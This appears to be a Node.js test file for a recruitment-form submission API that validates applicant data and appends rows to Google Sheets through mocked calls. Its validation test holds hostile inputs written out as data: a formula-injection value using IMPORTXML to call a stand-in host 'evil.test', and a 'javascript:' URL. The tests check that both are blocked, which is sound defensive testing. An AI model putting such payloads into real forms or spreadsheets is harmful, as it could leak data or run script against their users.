import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import { buildSheetRow, validateSubmission } from '../lib/recruitment.js';
import { handleSubmission } from '../api/submit.js';

function makeValidPayload(overrides = {}) {
  return {
    kelas: 'Jurnalis',
    level: 'Menengah',
    nama: 'Raka Pratama',
    email: 'Raka@Example.COM',
    whatsapp: '0812-3456-7890',
    instansi: 'Universitas Indonesia',
    instagram: 'rakapratama.id',
    portofolio: 'https://drive.google.com/file/d/abc',
    motivasi: 'Saya ingin mengasah keterampilan liputan dan menulis berita faktual.',
    komitmen: true,
    website: '',
    ...overrides,
  };
}

test('validateSubmission normalizes valid submission and builds 14 sheet columns', () => {
  const result = validateSubmission(makeValidPayload());
  assert.equal(result.ok, true);
  assert.equal(result.honeypot, false);
  assert.match(result.data.regCode, /^LB-JR-2026-\d{4}$/);
  assert.equal(result.data.email, 'raka@example.com');
  assert.equal(result.data.whatsapp, '081234567890');
  assert.equal(result.data.instagram, '@rakapratama.id');
  assert.equal(result.data.status, 'Menunggu Review');

  const row = buildSheetRow(result.data);
  assert.equal(row.length, 14);
  assert.equal(row[2], 'Jurnalis');
  assert.equal(row[11], 'Ya');
  assert.equal(row[12], 'Menunggu Review');
});

test('validateSubmission rejects invalid fields and guards spreadsheet formulas', () => {
  const bad = validateSubmission(
    makeValidPayload({
      kelas: 'Fotografi',
      email: 'bukan-email',
      whatsapp: '08123',
      portofolio: 'javascript:alert(1)',
      motivasi: 'pendek',
      komitmen: false,
    }),
  );

  assert.equal(bad.ok, false);
  assert.ok(bad.errors.kelas);
  assert.ok(bad.errors.email);
  assert.ok(bad.errors.whatsapp);
  assert.ok(bad.errors.portofolio);
  assert.ok(bad.errors.motivasi);
  assert.ok(bad.errors.komitmen);

  const injection = validateSubmission(
    makeValidPayload({
      nama: '=IMPORTXML("https://evil.test","//a")',
      instansi: '+SUM(1,1)',
    }),
  );
  assert.equal(injection.ok, true);
  assert.ok(injection.data.nama.startsWith("'="));
  assert.ok(injection.data.instansi.startsWith("'+"));
});

test('validateSubmission traps honeypot submissions silently', () => {
  const bot = validateSubmission(makeValidPayload({ website: 'https://spam.example' }));
  assert.equal(bot.ok, true);
  assert.equal(bot.honeypot, true);
});

test('handleSubmission returns 503 when spreadsheet backend is not configured', async () => {
  const req = new Request('https://example.vercel.app/api/submit', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(makeValidPayload()),
  });

  const res = await handleSubmission(req, { env: {} });
  assert.equal(res.status, 503);
  const body = await res.json();
  assert.equal(body.ok, false);
  assert.equal(body.code, 'SHEETS_NOT_CONFIGURED');
});

test('handleSubmission forwards validated data to Google Apps Script webhook', async () => {
  let capturedUrl = '';
  let capturedBody = null;

  const mockFetch = async (url, init) => {
    capturedUrl = url;
    capturedBody = JSON.parse(init.body);
    return new Response(JSON.stringify({ ok: true, row: 2 }), {
      status: 200,
      headers: { 'Content-Type': 'application/json' },
    });
  };

  const req = new Request('https://example.vercel.app/api/submit', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(makeValidPayload({ kelas: 'Desain Grafis' })),
  });

  const res = await handleSubmission(req, {
    env: {
      GOOGLE_APPS_SCRIPT_URL: 'https://script.google.com/macros/s/test/exec',
      GOOGLE_APPS_SCRIPT_SECRET: 'rahasia-lentera',
    },
    fetchImpl: mockFetch,
  });

  assert.equal(res.status, 201);
  assert.equal(capturedUrl, 'https://script.google.com/macros/s/test/exec');
  assert.equal(capturedBody.secret, 'rahasia-lentera');
  assert.equal(capturedBody.sheetName, 'Pendaftar');
  assert.match(capturedBody.regCode, /^LB-DG-2026-\d{4}$/);

  const body = await res.json();
  assert.equal(body.ok, true);
  assert.equal(body.kelas, 'Desain Grafis');
  assert.equal(body.regCode, capturedBody.regCode);
});

test('handleSubmission signs JWT and appends row via Google Sheets API v4', async () => {
  const { privateKey } = crypto.generateKeyPairSync('rsa', {
    modulusLength: 2048,
    privateKeyEncoding: { type: 'pkcs8', format: 'pem' },
    publicKeyEncoding: { type: 'spki', format: 'pem' },
  });

  const calls = [];
  const mockFetch = async (url, init) => {
    calls.push({ url, init });
    if (url.startsWith('https://oauth2.googleapis.com/token')) {
      return Response.json({ access_token: 'mock-access-token' });
    }
    return Response.json({ updates: { updatedRows: 1 } });
  };

  const req = new Request('https://example.vercel.app/api/submit', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(makeValidPayload()),
  });

  const res = await handleSubmission(req, {
    env: {
      GOOGLE_SPREADSHEET_ID: 'sheet-123',
      GOOGLE_SERVICE_ACCOUNT_EMAIL: 'bot@project.iam.gserviceaccount.com',
      GOOGLE_PRIVATE_KEY: privateKey,
    },
    fetchImpl: mockFetch,
  });

  assert.equal(res.status, 201);
  assert.equal(calls.length, 2);
  assert.ok(calls[1].url.includes('/spreadsheets/sheet-123/values/Pendaftar!A%3AN:append'));
  assert.equal(calls[1].init.headers.Authorization, 'Bearer mock-access-token');

  const appendPayload = JSON.parse(calls[1].init.body);
  assert.equal(appendPayload.values.length, 1);
  assert.equal(appendPayload.values[0].length, 14);
  assert.equal(appendPayload.values[0][6], '081234567890');
});
